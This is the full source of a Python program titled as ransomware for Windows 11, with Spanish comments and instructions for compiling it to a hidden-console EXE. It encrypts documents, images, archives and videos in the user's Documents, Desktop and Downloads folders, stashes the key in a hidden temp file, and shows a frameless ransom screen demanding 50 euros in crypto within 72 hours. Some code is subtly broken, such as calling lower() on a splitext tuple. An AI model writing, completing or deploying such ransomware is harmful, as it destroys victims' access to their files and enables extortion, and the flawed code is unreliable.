
# ============================================================
#  RANSOMWARE PARA WINDOWS 11
#  Ejecutar con: python ransom.py
#  Compilar a EXE: pyinstaller --onefile --noconsole ransom.py
# ============================================================

import os, sys, glob, shutil, time
from cryptography.fernet import Fernet
from tkinter import Tk, Label, Frame, StringVar, filedialog, messagebox
import tkinter.font as tkfont

# ── 1. CONFIGURACIÓN ────────────────────────────────────────
KEY        = Fernet.generate_key()            # clave aleatoria (32B)
EXT_OLD    = {".txt",".docx",".pdf",".jpg",".png",
              ".xlsx",".pptx",".mp4",".zip"}  # tipos a cifrar
EXT_NEW    = ".crypt"
CANDIDATES = [                                # carpetas objetivo
    os.path.join(os.path.expanduser("~"), "Documents"),
    os.path.join(os.path.expanduser("~"), "Desktop"),
    os.path.join(os.path.expanduser("~"), "Downloads"),
]
SKIP_DIRS  = {".git", "__pycache__", ".vscode", "AppData"}
EXE_NAME   = "ransom.exe"                     # nombre del .exe actual

# ── 2. CIFRADO ─────────────────────────────────────────────
def cifrar_archivo(ruta: str, fernet: Fernet) -> None:
    tmp = ruta + ".tmp"
    with open(ruta, "rb") as r, open(tmp, "wb") as w:
        w.write(fernet.encrypt(r.read()))
    os.replace(tmp, ruta + EXT_NEW)
    os.remove(ruta) if not os.path.exists(ruta) else None

def cifrar_todos() -> int:
    fernet = Fernet(KEY)
    count  = 0
    for carpeta in CANDIDATES:
        if not os.path.isdir(carpeta):
            continue
        for root, dirs, files in os.walk(carpeta):
            # no entrar a carpetas excluidas ni al propio script
            dirs[:] = [d for d in dirs if d.lower() not in SKIP_DIRS]
            for f in files:
                full = os.path.join(root, f)
                base, ext = os.path.splitext(f).lower()
                if ext in EXT_OLD and not base.endswith(EXT_NEW):
                    try:
                        cifrar_archivo(full, fernet)
                        count += 1
                    except PermissionError:
                        pass
    # guarda la clave en un archivo oculto (para que tú la recuperes)
    with open(os.path.join(os.environ["TEMP"], ".clave_ransom.key"), "wb") as k:
        k.write(KEY)
    return count

# ── 3. PANTALLA DE RESCATE ───────────────────────────────────
def mostrar_ventana():
    root = Tk()
    root.title("")
    root.geometry("520x400")
    root.resizable(False, False)
    root.configure(bg="#1a1a2e")

    # pantalla completa + sin barra de título
    root.overrideredirect(True)
    w, h = 520, 400
    x = (root.winfo_screenwidth()  - w) // 2
    y = (root.winfo_screenheight() - h) // 2
    root.geometry(f"{w}x{h}+{x}+{y}")

    f   = tkfont.Font(family="Segoe UI", size=14, weight="bold")
    fs  = tkfont.Font(family="Consolas",  size=9)

    Label(root, text="🔒  TUS ARCHIVOS ESTÁN CIFRADOS",
          font=f, fg="#e94560", bg="#1a1a2e").pack(pady=(30, 8))

    msg = (
        "Todos tus documentos han sido cifrados con AES-128.\n\n"
        "Para recuperarlos envía la clave a:\n"
        "  📧 pagos@ransom-ejemplo.com\n\n"
        "Paga 50 € en crypto dentro de 72 h\n"
        "o perderás tus archivos para siempre."
    )
    Label(root, text=msg, font=fs, fg="#eee", bg="#1a1a2e",
          justify="center").pack(pady=10)

    # botón "ver clave" (solo si eres tú)
    def ver_clave():
        with open(os.path.join(os.environ["TEMP"], ".clave_ransom.key"), "rb") as k:
            messagebox.showinfo("Clave", k.read().decode())
    Label(root, text="[Ctrl+V para pegar la clave]", font=fs, fg="#555",
          bg="#1a1a2e").pack(side="bottom", pady=(0, 8))

    root.bind("<Escape>", lambda e: root.destroy())
    root.mainloop()

# ── 4. PUNTO DE ENTRADA ─────────────────────────────────────
if __name__ == "__main__":
    os.chdir(os.path.dirname(sys.executable if getattr(sys, "frozen", False) else __file__))
    n = cifrar_todos()
    print(f"[OK] {n} archivos cifrados.")

    # opcional: borrar el .exe original (comenta si quieres conservar)
    # self = sys.executable
    # if getattr(sys, "frozen", False):
    #     os.replace(self, self + ".tmp")  # se reescribe en la próxima ejecución

    mostrar_ventana()
```
